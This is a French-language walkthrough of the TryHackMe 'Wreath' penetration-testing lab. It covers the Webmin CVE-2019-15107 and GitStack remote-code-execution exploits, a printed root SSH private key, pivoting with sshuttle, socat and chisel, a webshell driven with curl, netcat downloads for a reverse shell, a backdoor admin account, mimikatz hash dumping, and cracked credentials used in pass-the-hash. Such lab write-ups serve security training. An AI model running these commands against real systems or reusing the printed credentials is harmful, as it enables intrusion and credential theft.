# Wreath Network

Thomas a envoyé les informations suivantes sur le réseau:

---

*Il y a deux machines sur mon réseau domestique qui hébergent des projets 
et des choses sur lesquelles je travaille dans mon propre temps - l'une 
d'entre elles a un serveur Web qui est transféré au port, donc c'est 
votre chemin si vous pouvez trouver une vulnérabilité! Il sert un site 
Web qui est poussé vers mon serveur git
 à partir de mon propre PC pour le contrôle de version, puis cloné au 
serveur public. Voyez si vous pouvez entrer dans ceux-ci! Mon propre PC 
est également sur ce réseau, mais je doute que vous serez en mesure 
d'entrer dans cela car il a des protections activées, ne fonctionne pas 
avec quelque chose de vulnérable et ne peut pas être accessible par la 
section du réseau. Eh bien, je dis PC - c'est techniquement un serveur 
réutilisé parce que j'avais une licence de rechange qui traîne, mais la 
même différence.*

De cela, nous pouvons retirer les informations suivantes:

- Il y a trois machines sur le réseau
- Il y a au moins un serveur web public face
- Il y a un serveur git auto-hébergé quelque part sur le réseau
- Le serveur git est interne, de sorte que Thomas peut avoir poussé des informations sensibles
- Il y a un PC fonctionnant sur le réseau qui a un antivirus installé, ce
qui signifie que nous pouvons risquer une supposition que cela est
susceptible d'être Windows
- Par les sons de celui-ci, il est probable que ce soit la variante serveur de Windows, qui pourrait fonctionner en notre faveur
- Le PC Windows (supposé) ne peut pas être consulté directement depuis le serveur Web

C'est suffisant pour commencer !

## Enumeration

### Nmap

```jsx
Nmap scan report for 10.200.180.200
Host is up (0.11s latency).
Not shown: 14922 filtered tcp ports (no-response), 73 filtered tcp ports (admin-prohibited)
PORT      STATE  SERVICE    VERSION
22/tcp    open   ssh        OpenSSH 8.0 (protocol 2.0)
| ssh-hostkey: 
|   3072 9c:1b:d4:b4:05:4d:88:99:ce:09:1f:c1:15:6a:d4:7e (RSA)
|   256 93:55:b4:d9:8b:70:ae:8e:95:0d:c2:b6:d2:03:89:a4 (ECDSA)
|_  256 f0:61:5a:55:34:9b:b7:b8:3a:46:ca:7d:9f:dc:fa:12 (ED25519)

80/tcp    open   http       Apache httpd 2.4.37 ((centos) OpenSSL/1.1.1c)
|_http-server-header: Apache/2.4.37 (centos) OpenSSL/1.1.1c
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-title: Did not follow redirect to https://thomaswreath.thm

443/tcp   open   ssl/http   Apache httpd 2.4.37 ((centos) OpenSSL/1.1.1c)
| http-methods: 
|   Supported Methods: POST OPTIONS HEAD GET TRACE
|_  Potentially risky methods: TRACE
| tls-alpn: 
|_  http/1.1
|_http-server-header: Apache/2.4.37 (centos) OpenSSL/1.1.1c
| ssl-cert: Subject: commonName=thomaswreath.thm/organizationName=Thomas Wreath Development/stateOrProvinceName=East Riding Yorkshire/countryName=GB
| Issuer: commonName=thomaswreath.thm/organizationName=Thomas Wreath Development/stateOrProvinceName=East Riding Yorkshire/countryName=GB
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2025-12-22T11:07:38
| Not valid after:  2026-12-22T11:07:38
| MD5:   d49b:6c8e:cf85:3536:3a98:8293:4800:5d4e
|_SHA-1: baa6:ee24:2eda:b765:6cb9:6cac:b7d0:4a55:76ef:7396
|_http-title: Thomas Wreath | Developer
|_ssl-date: TLS randomness does not represent time

9090/tcp  closed zeus-admin

10000/tcp open   http       MiniServ 1.890 (Webmin httpd)
|_http-favicon: Unknown favicon MD5: 99F425766CF29EDA9D51DB4B6298FA83
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-title: Site doesn't have a title (text/html; Charset=iso-8859-1).

Aggressive OS guesses: Linux 4.15 (94%), Linux 2.6.32 - 3.13 (93%), Linux 5.0 - 5.14 (93%), Linux 3.10 - 4.11 (91%), Linux 3.2 - 4.14 (90%), Linux 4.15 - 5.19 (90%), Linux 2.6.32 - 3.10 (90%), HP P2000 G3 NAS device (89%), Linux 4.4 (89%), Linux 2.6.32 (88%)
No exact OS matches for host (test conditions non-ideal).
Uptime guess: 24.942 days (since Thu Nov 27 14:39:01 2025)
Network Distance: 2 hops
TCP Sequence Prediction: Difficulty=263 (Good luck!)
IP ID Sequence Generation: All zeros

TRACEROUTE (using port 9090/tcp)
HOP RTT       ADDRESS
1   130.97 ms 10.250.180.1
2   131.04 ms 10.200.180.200

```

## Webserver

Le site web n’était pas accessible via son adresse Ip , il fallait ajouter l’IP au fichier /etc/hosts pour avoir accès au site web.

### 80 http Apache httpd 2.4.37

```jsx
80/tcp    open   http       Apache httpd 2.4.37 ((centos) OpenSSL/1.1.1c)
|_http-server-header: Apache/2.4.37 (centos) OpenSSL/1.1.1c
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-title: Did not follow redirect to https://thomaswreath.thm
```

Informations 

![image.png](image.png)

### Port 10000  http MiniServ 1.890 (Webmin httpd)

```jsx
10000/tcp open   http       MiniServ 1.890 (Webmin httpd)
|_http-favicon: Unknown favicon MD5: 99F425766CF29EDA9D51DB4B6298FA83
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-title: Site doesn't have a title (text/html; Charset=iso-8859-1).
```

 Un problème a été découvert dans Webmin <=1,920. Le paramètre ancien dans password_change.cgi contient une vulnérabilité d'injection de commande: **CVE-2019-15107**

récupération du code d’exploitation dans le repos github suivant: [https://github.com/MuirlandOracle/CVE-2019-15107](https://github.com/MuirlandOracle/CVE-2019-15107)

Grace à cet exploit on a pu obtenir un shell sur le serveur distant comme on peut voir sur l’image ci dessous

![image.png](image%201.png)

Récupération de la clé privée ssh de l’utilisateur root pour une connection via ssh

```jsx
# cat /root/.ssh/id_rsa
-----BEGIN OPENSSH PRIVATE KEY-----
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
-----END OPENSSH PRIVATE KEY-----
```

Nous allons essaye de nous connecter avec la clé privée de l’utilisateur root

![image.png](image%202.png)

Nous avons un autre utilisateur sur le serveur, username:  twreath

## Pivoting

### Scan du réseau interne

```jsx
[root@prod-serv ~]# for i in {1..254}; do (ping -c 1 10.200.180.${i} | grep "bytes from" &); done
64 bytes from 10.200.180.1: icmp_seq=1 ttl=255 time=0.360 ms
64 bytes from 10.200.180.200: icmp_seq=1 ttl=64 time=0.049 ms
64 bytes from 10.200.180.250: icmp_seq=1 ttl=64 time=0.633 ms
[root@prod-serv ~]# 
```

Nous avons en suite transferé un binaire nmap static sur notre cible 

```jsx
[root@prod-serv tmp]# curl 10.250.180.8:8000/nmap-hackthus -o /tmp/nmap-hackthus && chmod +x /tmp/nmap-hackthus
  % Total    % Received % Xferd  Average Speed   Time    Time     Time  Current
                                 Dload  Upload   Total   Spent    Left  Speed
100 5805k  100 5805k    0     0   114k      0  0:00:50  0:00:50 --:--:-- 94777
[root@prod-serv tmp]# ls
agent            nmap-hackthus  systemd-private-6bae4d400d234181a03f5450e2005300-httpd.service-b2OWJC    win_shell.ps1
chisel           nmap.bin       systemd-private-6bae4d400d234181a03f5450e2005300-mariadb.service-HPIFom
chisel-Hackthus  prompt.sh      systemd-private-6bae4d400d234181a03f5450e2005300-php-fpm.service-9Ud9hf

```

il ya 2 hotes sur le réseau 10.200.180.150 et 10.200.180.100 , l’hote en point 100 n’est pas accessible depuis notre position actuel

### Scan Nmap sur l’hote 10.200.180.150

```jsx
[root@prod-serv tmp]# ./nmap-hackthus -Pn 10.200.180.150 -T4

Starting Nmap 6.49BETA1 ( http://nmap.org ) at 2025-12-30 22:41 GMT
Unable to find nmap-services!  Resorting to /etc/services
Cannot find nmap-payloads. UDP payloads are disabled.
Nmap scan report for ip-10-200-180-150.eu-west-1.compute.internal (10.200.180.150)
Cannot find nmap-mac-prefixes: Ethernet vendor correlation will not be performed
Host is up (-0.0043s latency).
Not shown: 6147 filtered ports
PORT     STATE SERVICE
80/tcp   open  http
3389/tcp open  ms-wbt-server
5985/tcp open  wsman
MAC Address: 06:64:CB:0C:1E:B3 (Unknown)

Nmap done: 1 IP address (1 host up) scanned in 33.29 seconds

```

Nous n’avons pas aux machines 10.200.180.150 et 10.200.180.100 depuis notre machine kali

## Pivoting with sshuttle

j’ai pivoté sur le réseau via sshuttle 

```jsx
┌──(hackthus💀kali)-[~/Workspace/Tryhackme/Wreath]
└─$ sshuttle -r root@10.200.180.200 --ssh-cmd "ssh -i /home/hackthus/Workspace/Tryhackme/Wreath/root_private_key" 10.200.180.0/24
c : Connected to server.
```

### Service http (port 80)

![image.png](image%203.png)

Il ya un portail de connexion  à l’addresse suivant : [http://10.200.180.150/registration/login/](http://10.200.180.150/registration/login/)

![image.png](image%204.png)

Nous voyons trois exploits disponible avec  searchsploit ,

```jsx
┌──(hackthus💀kali)-[~/Scripts/PyBuster]
└─$ searchsploit gitstack              
---------------------------------------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                                                      |  Path
---------------------------------------------------------------------------------------------------- ---------------------------------
GitStack - Remote Code Execution                                                                    | php/webapps/44044.md
GitStack - Unsanitized Argument Remote Code Execution (Metasploit)                                  | windows/remote/44356.rb
GitStack 2.3.10 - Remote Code Execution                                                             | php/webapps/43777.py
---------------------------------------------------------------------------------------------------- ------------------------
```

Nous récupérons l’exploit en local  avec la commande suivante : searchsploit -m php/webapps/43777.py    

```jsx
┌──(hackthus💀kali)-[~/Workspace/Tryhackme/Wreath/gitstack]
└─$ searchsploit -m php/webapps/43777.py        
  Exploit: GitStack 2.3.10 - Remote Code Execution
      URL: https://www.exploit-db.com/exploits/43777
     Path: /usr/share/exploitdb/exploits/php/webapps/43777.py
    Codes: N/A
 Verified: False
File Type: Python script, ASCII text executable
Copied to: /home/hackthus/Workspace/Tryhackme/Wreath/gitstack/43777.py

```

 nous devons les convertir en fins de ligne Linux en utilisant l'outil dos2unix

```jsx
                                                                                                                       
┌──(hackthus💀kali)-[~/Workspace/Tryhackme/Wreath/gitstack]
└─$ unix2dos 43777.py 
unix2dos: converting file 43777.py to DOS format...

```

![image.png](image%205.png)

Nous avons utiliser curl pour exécuter des commandes sur le system de la cible a travers notre exploit creé sur le serveur

```jsx
┌──(hackthus💀kali)-[~/Workspace/Tryhackme/Wreath/gitstack]
└─$ curl -X POST -d "a=whoami" http://10.200.180.150/web/exploit-hackthus.php

"nt authority\system"
```

Imposible de contacter mon attackbox depuis la cible :

![image.png](image%206.png)

Nous allons effectuer un relais de port via socat, pour cela nous récuperons le binaire static de socat et netcat (nc n’est pas présent sur la cible 1)

nous le téléchargeons sur notre cible 1 à la quelle nous avons un access via ssh  :

```jsx
[root@prod-serv Hackthus]# curl 10.250.180.8:5000/socat.exe -o socat-hackthus.exe
  % Total    % Received % Xferd  Average Speed   Time    Time     Time  Current
                                 Dload  Upload   Total   Spent    Left  Speed
100  297k  100  297k    0     0   134k      0  0:00:02  0:00:02 --:--:--  134k

[root@prod-serv Hackthus]# curl 10.250.180.8:5000/nc-hackthus -o nc-hackthus
  % Total    % Received % Xferd  Average Speed   Time    Time     Time  Current
                                 Dload  Upload   Total   Spent    Left  Speed
100  181k  100  181k    0     0   109k      0  0:00:01  0:00:01 --:--:--  109k
[root@prod-serv Hackthus]# ls
nc-hackthus  socat-hackthus  socat-hackthus.exe

```

je vais maintenat utiliser socat

```jsx
[root@prod-serv Hackthus]# ./socat-hackthus tcp-l:15500 tcp:10.250.180.8:443 &
[1] 2165

```

en suite nous allons utiliser payload powershell encode en urlencode pour un obtenir un shell sur la cible en 10.200.180.150

![image.png](image%207.png)

Nous avons un shell sur la cible 

![image.png](image%208.png)

Apres avoir obtenu un shell avec des privileges administrateur , nous créons un nouvel utilisateur et nous l’ajoutons au groups des administrateurs local et au groupe des utilisateur du burreau à distance

![image.png](image%209.png)

Vérification 

![image.png](image%2010.png)

## wsman port 5985

Nous utilisons ce compte pour obtenir une connection stable via le service wsman en utilisent evil-winrm

```jsx
evil-winrm -u 'hackthus' -p 'password123' -i 10.200.180.150
```

![image.png](image%2011.png)

![image.png](image%2012.png)

## RDP  port 3389

Nous utilisons xfreerdp pour obtenir une session sur la cible 2 via interface graphique en montant notre repertoire /tmp

```jsx
┌──(hackthus💀kali)-[~/Workspace/Tryhackme/Wreath]
└─$ xfreerdp3 /v:10.200.180.150 /u:hackthus /p:password123 /cert:ignore +clipboard /dynamic-resolution /drive:share,/share
```

![image.png](image%2013.png)

Nous chargeons en suite mimikatz sur la cible 

![image.png](image%2014.png)

élévation de privileges au niveau system 

![image.png](image%2015.png)

Dump des hashs des mot de passe locaux

![image.png](image%2016.png)

![image.png](image%2017.png)

Nous  craquon le hash NTLM de l’utilisateur Thomas via crackstation → [https://crackstation.net/](https://crackstation.net/)

![image.png](image%2018.png)

found identifients → thomas : i<3ruby et administrator : 37db630168e5f82aafa8461e05c6bbd1

### Pass-The-Hash

Nous allons ensuite utilisé le hash de l’utilisateur administrateur pour nous connecté avec evil-winrm

```jsx
┌──(hackthus💀kali)-[~/Workspace/Tryhackme/Wreath]
└─$ evil-winrm -u 'administrator' -H '37db630168e5f82aafa8461e05c6bbd1' -i 10.200.180.150
```

![image.png](image%2019.png)

## PC personnel Énumération

  Nous utilisons la commande suivante pour télécharger et injecté des modules powershell (Invoke-portscan dans ce cas précis)  présent sur l’attackbox directement en mémoire.

Contenu du repertoire /opt/scripts

![image.png](image%2020.png)

```jsx
┌──(hackthus💀kali)-[~]
└─$ sudo evil-winrm -u 'administrator' -H '37db630168e5f82aafa8461e05c6bbd1' -i 10.200.180.150 -s /opt/Scripts/  
```

![image.png](image%2021.png)

Nous utilisons la commande Invoke-portscan pour le initialiser le script et demarrer un scan sur les 50 ports les plus utiliser sur la en 10.200.180.100

```jsx
*Evil-WinRM* PS C:\Users\Administrator\Documents> Invoke-Portscan.ps1
*Evil-WinRM* PS C:\Users\Administrator\Documents> Invoke-Portscan -Hosts 10.200.180.100 -TopPorts 50
```

Le resultat du scan nous montre que nous avons 2 ports open sur la cible (80, 3389)

![image.png](image%2022.png)

## POVOTING

Nous commencons par ouvrire un port sur la machine 

```jsx
*Evil-WinRM* PS C:\Users\Administrator\Documents> netsh advfirewall firewall add rule name="Chisel-hackthus" dir=in action=allow protocol=tcp localport=47000
Ok.
```

Nous récupérons chisel pour windows sur le depot git via le lien suivant : https://github.com/jpillora/chisel/releases et nous le transferons sur la machine cible

```jsx
.\chisel-hackthus.exe server -p 47000 --socks5
```

![image.png](image%2023.png)

```jsx
chisel client 10.200.180.150:47000 9090:socks
```

![image.png](image%2024.png)

![image.png](image%2025.png)

![image.png](image%2026.png)

![image.png](image%2027.png)

Pour extraire les informations du dépôt, nous utilisons une suite d'outils appelée GitTools.

Clonez le dépôt GitTools dans votre répertoire actuel en utilisant :

```jsx

```

![image.png](image%2028.png)

```jsx
separator="=============="; for i in $(ls); do printf "\n\n$separator\n\033[4;1m$i\033[0m\n$(cat $i/commit-meta.txt)\n"; done; printf "\n\n$separator\n\n\n"
```

![image.png](image%2029.png)

## Analyse du code du site

![image.png](image%2030.png)

![image.png](image%2031.png)

![image.png](image%2032.png)

![image.png](image%2033.png)

## PHP Offuscation

![image.png](image%2034.png)

![image.png](image%2035.png)

![image.png](image%2036.png)

## Compilation de Netcat et de Reverse Shell !

Nous commencons par cloner le depot nc à l’adresse suivant :  [https://github.com/int0x33/nc.exe/](https://github.com/int0x33/nc.exe/)

```jsx
┌──(hackthus💀kali)-[~/Workspace/Tryhackme/Wreath]
└─$ git clone https://github.com/int0x33/nc.exe 
Cloning into 'nc.exe'...
remote: Enumerating objects: 13, done.
remote: Total 13 (delta 0), reused 0 (delta 0), pack-reused 13 (from 1)
Receiving objects: 100% (13/13), 114.07 KiB | 1.63 MiB/s, done.
                                                                                 
```

Nous allons recompilons le binaire nc, avant cela nous apportons quelque modifications au fichier makefile présent dans le depot, nous commentons les 2 premieres lignes et inserons la ligne suivante : CC=x86_64-w64-mingw32-gcc

![image.png](image%2037.png)

Nous pouvons en suite le compile avec la commande suivante :

```jsx
x86_64-w64-mingw32-gcc -std=gnu89 -DNDEBUG -DWIN32 -D_CONSOLE -DTELNET -DGAPING_SECURITY_HOLE getopt.c doexec.c netcat.c -lwsock32 -lkernel32 -luser32 -lwinmm -o nc.exe 
```

![image.png](image%2038.png)

Nous allons maintenant tranférer le binaire netcat sur notre cible,  nous utilisons les doubles backslach pour échapper au niveau de notre webshell

```jsx
curl http://10.250.180.2:8000/nc.exe -o c:\\windows\\temp\\hackthus-nc.exe
```

Ici nous n’avons aucune confirmation

![image.png](image%2039.png)

Mais en regardans les logs de notre server python nous pouvons voir que le fichier à bien été télécharger 

![image.png](image%2040.png)

Mettons en place un écouteur nc

Nous recevons notre shell inversé 

![image.png](image%2041.png)

## Elevation de privileges

Commençons par rechercher les services non standard

```jsx

```

![image.png](image%2042.png)

Tout d'abord, vérifions sous quel compte le service s'exécute :

```jsx

```

![image.png](image%2043.png)

Vérifions les permissions du répertoire. Si nous pouvons y écrire

```jsx
powershell "get-acl -Path 'C:\Program Files (x86)\System Explorer' | format-list"
```

![image.png](image%2044.png)

![image.png](image%2045.png)

![image.png](image%2046.png)

![image.png](image%2047.png)

![image.png](image%2048.png)

![image.png](image%2049.png)

![image.png](image%2050.png)

![image.png](image%2051.png)

![image.png](image%2052.png)

![image.png](image%2053.png)

![image.png](image%2054.png)

![image.png](image%2055.png)

![image.png](image%2056.png)